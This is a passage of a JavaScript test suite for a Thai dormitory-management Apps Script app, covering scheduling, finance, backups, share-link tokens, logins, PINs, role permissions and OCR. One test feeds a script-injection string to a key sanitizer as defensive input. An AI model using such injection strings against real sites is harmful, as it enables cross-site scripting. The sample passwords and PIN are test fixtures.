check('ล้างแอร์: สถานะอัตโนมัติ = นัดหมายแล้ว', acRec.status, 'นัดหมายแล้ว');
check('ล้างแอร์: รอบที่นับอัตโนมัติ', acRec.round, 1);
const acRec2 = saveAcService_({ room: '111', serviceDate: '2026-09-20' });
check('รอบที่ 2 ของห้องเดิมในปีเดียวกัน', acRec2.round, 2);
check('มีวันดำเนินการ -> ดำเนินการแล้ว', acRec2.status, 'ดำเนินการแล้ว');
deleteAcService_(acRec.id); deleteAcService_(acRec2.id);

const n = bulkBookAc_({ rooms: ['111','112','114'], bookDate: '2026-10-01', technician: 'ช่างสมชาย' });
check('นัดหลายห้องพร้อมกัน', n, 3);
readRows_(SHEETS.AC_SERVICE).filter(r => r.bookDate === '2026-10-01').forEach(r => deleteAcService_(r.id));

// ห้องพัดลม (ไม่มีแอร์): ไม่นับในตารางล้างแอร์ ไม่เตือน เปลี่ยนกลับได้
{
  const before = acMatrix_('all');
  const target = before.rooms.find(r => r.state === 'เกินกำหนด' || r.state === 'ยังไม่เคยล้าง');
  check('ห้องพัดลม: มีห้องที่ถูกเตือนล้างแอร์ไว้ทดสอบ', !!target, true);
  const room = target.room;
  check('ห้องพัดลม: ค่าเริ่มต้นทุกห้องเป็นห้องแอร์', listRooms_().flatMap(f => f.rooms).every(r => r.cooling === 'แอร์'), true);
  const r1 = api('room.setCooling', { room, cooling: 'พัดลม' });
  check('ห้องพัดลม: ตั้งผ่าน API ได้', [r1.ok, r1.data && r1.data.cooling], [true, 'พัดลม']);
  const m = acMatrix_('all');
  const fr = m.rooms.find(r => r.room === room);
  check('ห้องพัดลม: สถานะในตารางล้างแอร์', [fr.fan, fr.state, fr.nextDue], [true, 'ห้องพัดลม', '']);
  check('ห้องพัดลม: ไม่อยู่ในรายการถึงกำหนดล้าง', m.overdue.some(r => r.room === room), false);
  check('ห้องพัดลม: ไม่อยู่ในรายการยังไม่ได้ล้าง', m.roomsPending.indexOf(room), -1);
  check('ห้องพัดลม: จำนวนห้องแอร์ลดลง 1', [m.acRooms, m.fanRooms], [before.acRooms - 1, [room]]);
  check('ห้องพัดลม: แดชบอร์ดไม่เตือนล้างแอร์ห้องนี้', dashboard_('2026').alerts.some(a => a.module === 'ac' && String(a.title).indexOf(room) >= 0), false);
  check('ห้องพัดลม: ทะเบียนห้องรู้ว่าเป็นพัดลม', listRooms_().flatMap(f => f.rooms).find(r => r.room === room).cooling, 'พัดลม');
  check('ห้องพัดลม: หน้าห้องรู้ว่าเป็นพัดลม', roomProfile_(room).info.cooling, 'พัดลม');
  check('ห้องพัดลม: เก็บในชีต Settings', getSetting_('fan_rooms', ''), room);
  check('ห้องพัดลม: ป้ายชื่อในชีต Settings อ่านง่าย', readRows_(SHEETS.SETTINGS).find(r => r.key === 'fan_rooms').label, 'ห้องพัดลม (ไม่มีแอร์)');
  check('ห้องพัดลม: ตั้งซ้ำไม่เพิ่มซ้ำ', [setRoomCooling_(room, 'พัดลม').changed, getSetting_('fan_rooms', '')], [false, room]);
  check('ห้องพัดลม: ค่าแปลกปลอมถูกปฏิเสธ', api('room.setCooling', { room, cooling: 'อื่น ๆ' }).ok, false);
  // บันทึกข้อมูลห้องจากฟอร์ม (ติดตั้งแอร์แล้ว) → กลับเป็นห้องแอร์ และไม่มีคอลัมน์ใหม่ในชีต Rooms
  const saved = saveRoom_({ room, status: 'มีผู้เช่า', cooling: 'แอร์' });
  check('ติดตั้งแอร์: เปลี่ยนจากฟอร์มข้อมูลห้องได้', [saved.cooling, getSetting_('fan_rooms', '')], ['แอร์', '']);
  check('ติดตั้งแอร์: กลับมาเตือนล้างแอร์ตามปกติ', acMatrix_('all').overdue.some(r => r.room === room), true);
  check('ชีต Rooms ไม่มีคอลัมน์ใหม่', SCHEMA[SHEETS.ROOMS].some(c => c.key === 'cooling'), false);
  // นัดหลายห้อง/ปฏิทิน: ห้องพัดลมไม่มีครบรอบ
  setRoomCooling_(room, 'พัดลม');
  check('ห้องพัดลม: หลายห้องเรียงตามผังห้อง', (setRoomCooling_(ROOMS[0] === room ? ROOMS[1] : ROOMS[0], 'พัดลม'), getSetting_('fan_rooms', '').split(',').length), 2);
  setRoomCooling_(ROOMS[0] === room ? ROOMS[1] : ROOMS[0], 'แอร์');
  setRoomCooling_(room, 'แอร์');
  check('ห้องพัดลม: คืนค่าเดิมครบ', acMatrix_('all').acRooms, before.acRooms);
}

console.log('\n── 9. Dashboard & API ──');
const dash = dashboard_('2026');
check('dashboard มี 24 ห้อง', dash.building.totalRooms, 24);
check('dashboard มีรายการแจ้งเตือน', dash.alerts.length > 0, true);
near('หนี้คงเหลือรวมบนแดชบอร์ด', dash.debtMain.remaining, 8101346, 1);
const boot = api('app.bootstrap');
check('api bootstrap สำเร็จ', boot.ok, true);
check('bootstrap ส่ง 24 ห้อง', boot.data.rooms.length, 24);
check('bootstrap ส่งตัวเลือกหมวดหมู่', boot.data.schema.purchaseCategories.length > 5, true);
check('api คำสั่งผิดคืน error', api('ไม่มีจริง').ok, false);
check("api ทุก route เรียกได้", Object.keys(API_ROUTES).length, 207);

console.log('\n── 10. รายรับ-รายจ่ายรายเดือน ──');
check('นำเข้า 32 รายการ', readRows_(SHEETS.FINANCE).length, 32);
const fin = financeSummary_('2026');
near('รายรับค่าเช่าปี 2026', fin.income, 32 && fin.byKind.find(k => k.kind === 'รายรับค่าเช่า').total, 0);
check('รายรับ > รายจ่าย (หอมีกำไร)', fin.net > 0, true);
check('แยก 12 เดือนครบ', fin.byMonth.length, 12);
check('กำไรสุทธิ = รายรับ - รายจ่าย', Math.round(fin.net), Math.round(fin.income - fin.expense));
const finRec = saveFinance_({ date: '2026-09-30', kind: 'ค่าไฟฟ้า', amount: 12000 });
check('เติมปี/เดือนอัตโนมัติ', [finRec.year, finRec.month], [2026, 9]);
check('เติมประเภทอัตโนมัติ', finRec.flow, 'รายจ่าย');
check('รายรับถูกจัดฝั่งถูก', saveFinance_({ date: '2026-09-30', kind: 'รายรับค่าเช่า', amount: 1 }).flow, 'รายรับ');
readRows_(SHEETS.FINANCE).filter(r => r.date === '2026-09-30').forEach(r => deleteFinance_(r.id));

console.log('\n── 11. รายงาน & สำรองข้อมูล ──');
const cpr = costPerRoom_('all');
check('ค่าใช้จ่ายรายห้อง ครบ 24 ห้อง', cpr.rooms.length, 24);
check('เรียงจากมากไปน้อย', cpr.rooms[0].total >= cpr.rooms[23].total, true);
const up = upcomingSchedule_(365);
check('ปฏิทินงานที่จะถึงทำงาน', Array.isArray(up), true);
const dump = exportAll_();
check('สำรองครบทุกชีตที่ส่งออกได้', Object.keys(dump.sheets).length, hostSheets_().length - EXPORT_SKIP_SHEETS.length);
check('ไฟล์สำรองไม่มีชีต Sessions', dump.sheets[SHEETS.SESSIONS], undefined);
check('สำรองรายการซื้อครบ', dump.counts.Purchases, 94);
const csv = exportCsv_(SHEETS.PURCHASES);
check('CSV มีหัวตาราง', csv.content.indexOf('รายการสินค้า') > 0, true);
check('CSV มี 95 บรรทัด (หัว + 94)', csv.content.split('\r\n').length, 95);
const before = readRows_(SHEETS.PURCHASES).length;
importAll_({ data: dump, mode: 'merge' });
check('นำเข้าแบบ merge ไม่ทำข้อมูลซ้ำ', readRows_(SHEETS.PURCHASES).length, before);

console.log('\n── 12. สิทธิ์เข้าใช้งานผ่านลิงก์ ──');
// จำลองผู้เปิดลิงก์แบบไม่ล็อกอิน (deploy แบบ Anyone จะได้อีเมลว่าง)
const realUser = global.Session.getActiveUser;
global.Session.getActiveUser = () => ({ getEmail: () => '' });

const adminKey = getSetting_('admin_token', '');
const viewKey = getSetting_('view_token', '');
check('สร้างกุญแจผู้ดูแลแล้ว', adminKey.length >= 20, true);
check('สร้างกุญแจแชร์แล้ว', viewKey.length >= 20, true);
check('กุญแจสองชุดไม่ซ้ำกัน', adminKey !== viewKey, true);

// ลิงก์แชร์ต้องถูกเปิดสวิตช์ก่อนถึงใช้ได้ (ค่าตั้งต้นคือปิด)
setSetting_('share_link_enabled', 'เปิด');
const roleOf = k => resolveActor_({ _key: k }).role;
check('ไม่มีกุญแจ → ไม่มีสิทธิ์', roleOf(''), 'none');
check('กุญแจกู้ระบบ → ผู้ดูแล', roleOf(adminKey), ROLE.ADMIN);
check('กุญแจแชร์ → ดูอย่างเดียว', roleOf(viewKey), ROLE.VIEWER);
check('กุญแจมั่ว → ไม่มีสิทธิ์', roleOf('xxxxxxxxxxxxxxxxxxxxxx'), 'none');
setSetting_('share_link_enabled', 'ปิด');
check('ปิดสวิตช์แล้วกุญแจแชร์ใช้ไม่ได้', roleOf(viewKey), 'none');
check('ปิดสวิตช์ไม่กระทบกุญแจกู้ระบบ', roleOf(adminKey), ROLE.ADMIN);
setSetting_('share_link_enabled', 'เปิด');

check('ไม่มีกุญแจ อ่านข้อมูลไม่ได้', api('purchase.list', { year: 'all' }).ok, false);
check('กุญแจแชร์ อ่านข้อมูลได้', api('purchase.list', { year: 'all', _key: viewKey }).ok, true);
check('กุญแจแชร์ แก้ข้อมูลไม่ได้',
  api('purchase.save', { _key: viewKey, record: { item: 'แอบเพิ่ม', price: 1, buyDate: '2026-01-01' } }).ok, false);
check('จำนวนรายการไม่เปลี่ยนหลังถูกปฏิเสธ', readRows_(SHEETS.PURCHASES).length, 94);
check('กุญแจแชร์ ลบไม่ได้', api('purchase.delete', { _key: viewKey, id: 'x' }).ok, false);
check('กุญแจแชร์ กู้คืนข้อมูลไม่ได้', api('backup.import', { _key: viewKey, data: {} }).ok, false);
check('กุญแจแชร์ ออกลิงก์ใหม่ไม่ได้', api('share.rotateToken', { _key: viewKey }).ok, false);
check('กุญแจแชร์ ขอดูลิงก์ไม่ได้เลย', api('share.links', { _key: viewKey }).ok, false);
check('กุญแจแชร์ ไม่เห็นลิงก์ Google Sheet', api('app.bootstrap', { _key: viewKey }).data.sheetUrl, '');

const added = api('purchase.save', { _key: adminKey, record: { item: 'ผู้ดูแลเพิ่มได้', price: 99, buyDate: '2026-01-01' } });
check('กุญแจผู้ดูแล แก้ข้อมูลได้', added.ok, true);
check('ผู้ดูแลเห็นลิงก์ Google Sheet', api('app.bootstrap', { _key: adminKey }).data.sheetUrl.length > 0, true);
check('ผู้ดูแลแก้ไขได้ (canEdit)', api('app.bootstrap', { _key: adminKey }).data.canEdit, true);
check('ผู้ดูลิงก์แชร์แก้ไม่ได้ (canEdit)', api('app.bootstrap', { _key: viewKey }).data.canEdit, false);
check('ผู้ดูลิงก์แชร์ไม่ใช่ผู้ดูแล', api('app.bootstrap', { _key: viewKey }).data.isAdmin, false);
check('Apps Script ไม่เปิดเมนูตั้งค่าบิล (billSettings = false)', api('app.bootstrap', { _key: adminKey }).data.billSettings, false);
api('purchase.delete', { _key: adminKey, id: added.data.id });

const rotated = api('share.rotateToken', { _key: adminKey }).data;
check('ออกลิงก์แชร์ใหม่แล้วกุญแจเปลี่ยน', rotated.token !== viewKey, true);
check('กุญแจแชร์เดิมใช้ไม่ได้อีก', roleOf(viewKey), 'none');
check('กุญแจแชร์ใหม่ใช้ได้', roleOf(rotated.token), ROLE.VIEWER);
check('ออกลิงก์ใหม่ไม่กระทบกุญแจกู้ระบบ', roleOf(adminKey), ROLE.ADMIN);
global.Session.getActiveUser = realUser;
check('เจ้าของชีตเข้าได้แม้ไม่มีกุญแจ', roleOf(''), ROLE.ADMIN);

console.log('\n── 13. ตัวติดตั้งรวบยอด START_HERE ──');
{
  // ล้างทุกอย่างแล้วติดตั้งใหม่ด้วยฟังก์ชันเดียว เหมือนที่ผู้ใช้จะกดจริง
  const st = require('./mock-gas.js').store;
  st.sheets.clear();
  Object.keys(PropertiesService.getScriptProperties()).length;
  ['SEEDED_V1'].forEach(k => PropertiesService.getScriptProperties().deleteProperty(k));
  const out = START_HERE();
  check('START_HERE รันจบและคืนสรุป', typeof out === 'string' && out.indexOf('ติดตั้งเรียบร้อย') > 0, true);
  check('สร้างชีตครบทุกแท็บ',
    hostSheets_().every(n => !!SpreadsheetApp.getActiveSpreadsheet().getSheetByName(n)), true);
  check('นำเข้าข้อมูลครบ 94 รายการซื้อ', readRows_(SHEETS.PURCHASES).length, 94);
  check('ทะเบียนห้อง 24 ห้อง', readRows_(SHEETS.ROOMS).length, 24);
  check('ออกกุญแจให้แล้วทั้งสองชุด',
    getSetting_('admin_token', '').length >= 20 && getSetting_('view_token', '').length >= 20, true);
  check('บอกวิธี deploy ต่อเมื่อยังไม่ได้ deploy', out.indexOf('Web app') > 0 || out.indexOf('ลิงก์เข้าใช้งาน') > 0, true);
  const again = START_HERE();
  check('รันซ้ำไม่ทำข้อมูลซ้ำ', readRows_(SHEETS.PURCHASES).length, 94);
  check('รันซ้ำไม่สร้างห้องซ้ำ', readRows_(SHEETS.ROOMS).length, 24);
}

console.log('\n── 13b. ลิงก์ /dev กับ /exec ──');
check('รู้จักลิงก์ทดสอบ /dev', isTestUrl_('https://script.google.com/macros/s/AKfy/dev'), true);
check('รู้จักลิงก์ทดสอบ /dev ที่มี query', isTestUrl_('https://script.google.com/macros/s/AKfy/dev?key=abc'), true);
check('ลิงก์ /exec ไม่ใช่ลิงก์ทดสอบ', isTestUrl_('https://script.google.com/macros/s/AKfy/exec'), false);
{
  const real = global.ScriptApp.getService;
  global.ScriptApp.getService = () => ({ getUrl: () => 'https://script.google.com/macros/s/AKfy/dev' });
  const m = linksMessage_();
  check('เตือนเมื่อยังไม่ได้ deploy', m.indexOf('/dev') > 0 && m.indexOf('แชร์ให้คนอื่นไม่ได้') > 0, true);
  check('บอกวิธี deploy ต่อ', m.indexOf('Who has access') > 0, true);
  check('กรณี /dev ยังบอกกุญแจให้เอาไปต่อเอง',
    m.indexOf('?key=' + getSetting_('admin_token','')) > 0 &&
    m.indexOf('?key=' + getSetting_('view_token','')) > 0, true);
  check('อธิบายกรณีที่ deploy ไปแล้วด้วย', m.indexOf('Manage deployments') > 0, true);

  global.ScriptApp.getService = () => ({ getUrl: () => 'https://script.google.com/macros/s/AKfy/exec' });
  const m2 = linksMessage_();
  check('ลิงก์ /exec แสดงกุญแจครบสองชุด',
    m2.indexOf('/exec?key=' + getSetting_('admin_token','')) > 0 &&
    m2.indexOf('/exec?key=' + getSetting_('view_token','')) > 0, true);

  // เปิดเว็บแอปครั้งเดียว ระบบต้องจำ URL จริงไว้เอง
  setSetting_('webapp_url', '');
  rememberExecUrl_();
  check('เปิด /exec แล้วระบบจำ URL ไว้', getSetting_('webapp_url',''), 'https://script.google.com/macros/s/AKfy/exec');

  // จำแล้ว ต่อให้กลับมารันจากหน้าแก้ไขโค้ด (ได้ /dev) ก็ยังให้ลิงก์จริงได้
  global.ScriptApp.getService = () => ({ getUrl: () => 'https://script.google.com/macros/s/AKfy/dev' });
  check('จำแล้วให้ลิงก์จริงได้แม้รันจากหน้าแก้ไขโค้ด',
    linksMessage_().indexOf('/exec?key=' + getSetting_('admin_token','')) > 0, true);
  check('ลิงก์ /dev ไม่ถูกจำ', (rememberExecUrl_(), getSetting_('webapp_url','')),
    'https://script.google.com/macros/s/AKfy/exec');

  // วาง URL เองในชีต Settings ก็ใช้ได้
  setSetting_('webapp_url', 'https://script.google.com/macros/s/PASTED/exec');
  check('วาง URL เองในชีตแล้วใช้ได้',
    linksMessage_().indexOf('/macros/s/PASTED/exec?key=') > 0, true);
  setSetting_('webapp_url', '');
  global.ScriptApp.getService = real;
}
check('กรองกุญแจตัดอักขระอันตรายทิ้ง', safeKey_('ab"><script>x</script>-1_2'), 'abscriptxscript-1_2');
check('กรองกุญแจไม่แตะตัวอักษรปกติ', safeKey_('qMYhE5AEcDsyk6WMCQJLMTfPdN'), 'qMYhE5AEcDsyk6WMCQJLMTfPdN');

console.log('\n── 14. อัปเดตสด & สำรองลง Drive ──');
const v1 = dataVersion_();
check('รุ่นข้อมูลเป็นตัวเลขเวลา', typeof v1 === 'number' && v1 > 0, true);
require('./mock-gas.js').store.lastUpdated = new Date(v1 + 60000);
check('แก้ชีตแล้วรุ่นข้อมูลเปลี่ยน', dataVersion_() !== v1, true);
check('app.version เรียกได้ด้วยกุญแจแชร์', api('app.version', { _key: rotated.token }).ok, true);

const bk = backupToDrive_();
check('สำรองลง Drive สำเร็จ', /^the-m-corner-ap-.*\.json$/.test(bk.name), true);
check('ไฟล์สำรองมีข้อมูลครบทุกชีตที่ส่งออกได้', Object.keys(bk.counts).length, hostSheets_().length - EXPORT_SKIP_SHEETS.length);
check('ไฟล์สำรองที่เพิ่งสร้างอยู่ในประวัติ',
  listBackups_().some(b => b.name === bk.name), true);
setSetting_('backup_keep', '2');
backupToDrive_(); backupToDrive_(); backupToDrive_();
check('เก็บย้อนหลังตามที่ตั้งไว้ (2 ชุด)', listBackups_().length, 2);
setSetting_('backup_keep', '30');

console.log('\n── 15. ค้นหา & แจ้งเตือน ──');
check('ค้นหา "ยาแนว" เจอ', globalSearch_('ยาแนว').length > 0, true);
check('ค้นหาสั้นเกินไปคืนว่าง', globalSearch_('ก').length, 0);
const digest = buildDigest_();
check('สรุปแจ้งเตือนสร้างได้', !!digest.generatedAt, true);
check('ส่งอีเมลได้', String(sendDigestNow()).indexOf('ส่งสรุป') === 0, true);

console.log('\n── 16. บัญชีผู้ใช้ · ล็อกอิน · PIN ──');
{
  const realUser2 = global.Session.getActiveUser;
  global.Session.getActiveUser = () => ({ getEmail: () => '' });   // ผู้ใช้ทั่วไป ไม่ใช่เจ้าของชีต
  const admKey = getSetting_('admin_token', '');

  // --- ผู้ดูแลคนแรกถูกสร้างตอนติดตั้ง ---
  check('มีบัญชี admin ตอนติดตั้ง', !!findUser_('admin'), true);
  check('admin เป็นผู้ดูแล', findUser_('admin').role, ROLE.ADMIN);
  check('รหัสผ่านเก็บแบบเข้ารหัส ไม่ใช่ข้อความเปล่า', findUser_('admin').passHash.length >= 40, true);

  // --- ตั้งรหัสผ่านที่รู้ค่าเพื่อทดสอบ ---
  const u0 = findUser_('admin');
  const salt0 = randomToken_(16);
  updateRow_(SHEETS.USERS, u0._row, Object.assign({}, u0, {
    passSalt: salt0, passHash: hashSecret_('AdminPass123', salt0), mustChange: false
  }));

  check('รหัสผ่านผิด ล็อกอินไม่ผ่าน', (() => { try { login_('admin','ผิดแน่'); return false; } catch(e){ return true; } })(), true);

  const ses = login_('admin', 'AdminPass123');
  check('ล็อกอินถูกต้องได้รหัสอ้างอิง', ses.session.length >= 30, true);
  check('ล็อกอินคืนบทบาทมาด้วย', ses.user.role, ROLE.ADMIN);
  check('รหัสอ้างอิงใช้ระบุตัวตนได้', sessionUser_(ses.session).username, 'admin');
  check('รหัสอ้างอิงมั่วใช้ไม่ได้', sessionUser_('ไม่มีจริงเลยนะ'), null);

  // --- ตรวจสิทธิ์ผ่าน api() จริง ---
  check('มี session แล้วอ่านข้อมูลได้', api('purchase.list', { _session: ses.session, year:'all' }).ok, true);
  check('มี session แล้วแก้ข้อมูลได้',
    api('purchase.save', { _session: ses.session, record:{ item:'ทดสอบสิทธิ์', price:1, buyDate:'2026-01-01' } }).ok, true);
  const tmpRow = api('purchase.list', { _session: ses.session, year:'all' }).data.filter(r=>r.item==='ทดสอบสิทธิ์')[0];
  if (tmpRow) api('purchase.delete', { _session: ses.session, id: tmpRow.id });

  // --- สร้างผู้ใช้สามระดับ ---
  check('ผู้ดูแลสร้างผู้ใช้ได้',
    api('user.save', { _session: ses.session, record:{ username:'viewer1', name:'คนดู', role:'ดูอย่างเดียว', password:'ViewPass123' } }).ok, true);
  check('สร้างผู้ใช้แก้ไขได้',
    api('user.save', { _session: ses.session, record:{ username:'editor1', name:'คนแก้', role:'แก้ไขได้', password:'EditPass123' } }).ok, true);
  check('ชื่อผู้ใช้ผิดรูปแบบถูกปฏิเสธ',
    api('user.save', { _session: ses.session, record:{ username:'ก', name:'x', role:'ดูอย่างเดียว', password:'12345678' } }).ok, false);
  check('รหัสผ่านสั้นเกินถูกปฏิเสธ',
    api('user.save', { _session: ses.session, record:{ username:'shorty', name:'x', role:'ดูอย่างเดียว', password:'123' } }).ok, false);

  const vs = login_('viewer1', 'ViewPass123').session;
  const es = login_('editor1', 'EditPass123').session;

  check('คนดูอ่านข้อมูลได้', api('purchase.list', { _session: vs, year:'all' }).ok, true);
  check('คนดูแก้ข้อมูลไม่ได้',
    api('purchase.save', { _session: vs, record:{ item:'แอบเพิ่ม', price:1, buyDate:'2026-01-01' } }).ok, false);
  check('คนดูสำรองข้อมูลไม่ได้ (ไฟล์มีข้อมูลบัญชีคนอื่น)', api('backup.export', { _session: vs }).ok, false);
  check('คนดูดึง CSV ไม่ได้', api('backup.csv', { _session: vs, sheet: SHEETS.USERS }).ok, false);
  check('คนดูจัดการผู้ใช้ไม่ได้', api('user.list', { _session: vs }).ok, false);
  check('คนดูอัปโหลดไฟล์เข้า Drive เจ้าของไม่ได้',
    api('file.upload', { _session: vs, bucket:'misc', files:[{ name:'x.jpg', mimeType:'image/jpeg', dataUrl:'data:image/jpeg;base64,QUJD' }] }).ok, false);
  check('คนดูลบไฟล์แนบไม่ได้', api('file.trash', { _session: vs, id:'FILE1' }).ok, false);
  check('คนดูสั่งอ่านรูปไม่ได้ (เปลืองโควตา Drive เจ้าของ)',
    api('ocr.read', { _session: vs, dataUrl:'data:image/jpeg;base64,QUJD' }).ok, false);
  check('คนดูเปลี่ยนรหัสผ่านตัวเองได้ (ไม่ใช่การแก้ข้อมูลหอ)',
    api('auth.changePassword', { _session: vs, oldPassword:'ViewPass123', newPassword:'ViewPass456' }).ok, true);
  api('auth.changePassword', { _session: vs, oldPassword:'ViewPass456', newPassword:'ViewPass123' });
  check('คนดูแก้การตั้งค่าไม่ได้', api('settings.save', { _session: vs, values:{ building_name:'ยึดแล้ว' } }).ok, false);

  check('คนแก้ไขได้ เพิ่มข้อมูลได้',
    api('purchase.save', { _session: es, record:{ item:'คนแก้เพิ่ม', price:5, buyDate:'2026-01-01' } }).ok, true);
  check('คนแก้ไขได้ จัดการผู้ใช้ไม่ได้', api('user.list', { _session: es }).ok, false);
  check('คนแก้ไขได้ ดูการตั้งค่าได้', api('settings.list', { _session: es }).ok, true);
  check('คนแก้ไขได้ ไม่เห็นปุ่มบันทึกการตั้งค่า', api('settings.list', { _session: es }).data.canEdit, false);
  const mine = api('purchase.list', { _session: es, year:'all' }).data.filter(r=>r.item==='คนแก้เพิ่ม')[0];
  if (mine) api('purchase.delete', { _session: es, id: mine.id });

  // --- ชีตลับต้องไม่หลุดออกไปทางไฟล์สำรอง ---
  const admDump = api('backup.export', { _session: ses.session });
  check('ผู้ดูแลสำรองข้อมูลได้', admDump.ok, true);
  check('ไฟล์สำรองไม่มีรหัสอ้างอิงของใครเลย', admDump.data.sheets[SHEETS.SESSIONS], undefined);
  check('ส่งออก Sessions เป็น CSV ไม่ได้', api('backup.csv', { _session: ses.session, sheet: SHEETS.SESSIONS }).ok, false);

  // --- PIN 6 หลัก ---
  const pinRes = api('auth.setPin', { _session: ses.session, pin:'482913', device:'เครื่องทดสอบ' });
  check('ตั้ง PIN สำเร็จ', pinRes.ok, true);
  const dev = pinRes.data.device;
  check('PIN เดาง่ายถูกปฏิเสธ', api('auth.setPin', { _session: ses.session, pin:'111111' }).ok, false);
  check('PIN ไม่ครบ 6 หลักถูกปฏิเสธ', api('auth.setPin', { _session: ses.session, pin:'123' }).ok, false);

  check('ปลดล็อกด้วย PIN ผิดไม่ได้', api('auth.unlock', { device: dev, pin:'000000' }).ok, false);
  const un = api('auth.unlock', { device: dev, pin:'482913' });
  check('ปลดล็อกด้วย PIN ถูกได้ session ใหม่', un.ok, true);
  check('session จาก PIN ใช้งานได้จริง', sessionUser_(un.data.session).username, 'admin');
  check('รหัสอุปกรณ์ใช้แทน session ไม่ได้', sessionUser_(dev), null);

  check('อุปกรณ์โผล่ในรายการของเจ้าตัว', api('auth.devices', { _session: ses.session }).data.length >= 1, true);
  check('รายชื่ออุปกรณ์ไม่มี PIN ติดมาด้วย',
    Object.keys(api('auth.devices', { _session: ses.session }).data[0]).indexOf('pinHash'), -1);

  // ใส่ PIN ผิดครบโควตาแล้วอุปกรณ์ต้องถูกยกเลิก
  for (let i = 0; i < 5; i++) api('auth.unlock', { device: dev, pin:'000001' });
  check('ใส่ PIN ผิด 5 ครั้งแล้วอุปกรณ์ถูกยกเลิก', api('auth.unlock', { device: dev, pin:'482913' }).ok, false);

  // --- ล็อกบัญชีเมื่อใส่รหัสผ่านผิดหลายครั้ง ---
  setSetting_('login_max_fail', '3');
  for (let i = 0; i < 3; i++) { try { login_('viewer1','ผิด'); } catch(e){} }
  check('ใส่รหัสผ่านผิดครบโควตาแล้วบัญชีถูกล็อก',
    (() => { try { login_('viewer1','ViewPass123'); return false; } catch(e){ return /รออีก/.test(e.message); } })(), true);
  const vlock = findUser_('viewer1');
  updateRow_(SHEETS.USERS, vlock._row, Object.assign({}, vlock, { lockUntil:'', failCount:0 }));
  check('ปลดล็อกแล้วเข้าได้ตามปกติ', login_('viewer1','ViewPass123').user.username, 'viewer1');
  setSetting_('login_max_fail', '5');

  // --- กันไม่ให้ระบบเหลือผู้ดูแลศูนย์คน ---
  check('ลดสิทธิ์ผู้ดูแลคนสุดท้ายไม่ได้',
    api('user.save', { _session: ses.session, record:{ username:'admin', name:'ผู้ดูแลระบบ', role:'ดูอย่างเดียว' } }).ok, false);
  check('ลบบัญชีตัวเองไม่ได้', api('user.delete', { _session: ses.session, username:'admin' }).ok, false);
  check('ลบผู้ใช้คนอื่นได้', api('user.delete', { _session: ses.session, username:'viewer1' }).ok, true);
  check('ลบแล้วล็อกอินไม่ได้อีก', (() => { try { login_('viewer1','ViewPass123'); return false; } catch(e){ return true; } })(), true);

  // --- ระงับบัญชี ---
  api('user.save', { _session: ses.session, record:{ username:'editor1', name:'คนแก้', role:'แก้ไขได้', status:'ระงับ' } });
  check('บัญชีที่ถูกระงับใช้ session เดิมต่อไม่ได้', api('purchase.list', { _session: es, year:'all' }).ok, false);
  check('บัญชีที่ถูกระงับล็อกอินใหม่ไม่ได้',
    (() => { try { login_('editor1','EditPass123'); return false; } catch(e){ return true; } })(), true);

  // --- ออกจากระบบ ---
  const tmpSes = login_('admin','AdminPass123').session;
  check('ก่อนออกจากระบบใช้งานได้', api('purchase.list', { _session: tmpSes, year:'all' }).ok, true);
  api('auth.logout', { _session: tmpSes });
  check('ออกจากระบบแล้วใช้ไม่ได้', api('purchase.list', { _session: tmpSes, year:'all' }).ok, false);
  check('ระบบบอกให้กลับไปล็อกอิน', api('purchase.list', { _session: tmpSes, year:'all' }).needLogin, true);

  // --- คำสั่งที่เปิดให้เรียกก่อนล็อกอิน ---
  check('auth.me เรียกได้โดยไม่ต้องล็อกอิน', api('auth.me', {}).ok, true);
  check('ยังไม่ล็อกอิน signedIn เป็นเท็จ', api('auth.me', {}).data.signedIn, false);
  check('กุญแจกู้ระบบยังเข้าได้เสมอ', api('auth.me', { _key: admKey }).data.isAdmin, true);

  global.Session.getActiveUser = realUser2;
}

console.log('\n── 17. หน้าตั้งค่า ──');
{
  const admKey = getSetting_('admin_token', '');
  const sl = api('settings.list', { _key: admKey });
  check('ผังหน้าตั้งค่าโหลดได้', sl.ok, true);
  check('มีหลายหมวด', sl.data.groups.length >= 6, true);
  const allKeys = sl.data.groups.reduce((a,g) => a.concat(g.items.map(i=>i.key)), []);
  check('มีตัวเลือกธีมให้ตั้ง', allKeys.indexOf('theme') >= 0, true);
  check('ไม่ส่งรหัสเข้าตึกออกไปหน้าเว็บ', allKeys.indexOf('door_code'), -1);
  check('ไม่ส่งกุญแจผู้ดูแลออกไปหน้าเว็บ', allKeys.indexOf('admin_token'), -1);

  check('บันทึกค่าที่ถูกต้องได้',
    api('settings.save', { _key: admKey, values:{ ac_cycle_months:'4' } }).ok, true);
  check('ค่าถูกบันทึกลงชีตจริง', getSetting_('ac_cycle_months',''), '4');
  check('ตัวเลขที่ไม่ใช่ตัวเลขถูกปฏิเสธ',
    api('settings.save', { _key: admKey, values:{ ac_cycle_months:'หกเดือน' } }).ok, false);
  check('ค่านอกตัวเลือกถูกปฏิเสธ',
    api('settings.save', { _key: admKey, values:{ theme:'สายรุ้ง' } }).ok, false);
  check('ค่าลับแก้ผ่านหน้าเว็บไม่ได้',
    (api('settings.save', { _key: admKey, values:{ admin_token:'ยึดระบบ' } }).ok &&
     getSetting_('admin_token','') === admKey), true);
  api('settings.save', { _key: admKey, values:{ ac_cycle_months:'6' } });
}

console.log('\n── 18. อ่านข้อความจากรูป (OCR) ──');
{
  const st = require('./mock-gas.js').store;
  const admKey = getSetting_('admin_token', '');
  st.ocrText = [
    'ร้านไทยวัสดุ สาขาบางแค',
    'วันที่ 01/09/2569',
    'ปั๊มน้ำ 750W 4,250.00',
    'สายไฟ VAF 2x1.5 350.00',
    'รวมทั้งสิ้น 4,600.00'
  ].join('\n');

  const r = api('ocr.read', { _key: admKey, dataUrl:'data:image/jpeg;base64,QUJD', context:'purchase' });
  check('อ่านรูปแล้วคืนผลได้', r.ok, true);
  check('จับยอดรวมได้', r.data.guess.amount, 4600);
  check('จับวันที่ พ.ศ. แล้วแปลงเป็น ค.ศ.', r.data.guess.date, '2026-09-01');
  check('จับชื่อร้านได้', r.data.guess.vendor, 'ร้านไทยวัสดุ สาขาบางแค');
  check('แยกรายการสินค้าได้', r.data.guess.items.length, 2);
  check('ชื่อสินค้าไม่โดนตัดตัวเลขในชื่อทิ้ง', r.data.guess.items[0].name, 'ปั๊มน้ำ 750W');
  check('จับคู่ช่องให้ฟอร์มซื้อของ', r.data.guess.fields.buyDate, '2026-09-01');
  check('เรียก Drive แล้วลบไฟล์ชั่วคราวทิ้ง', st.fetches.length >= 2, true);

  // ---- สลิปโอนเงินจากแอปธนาคาร ----
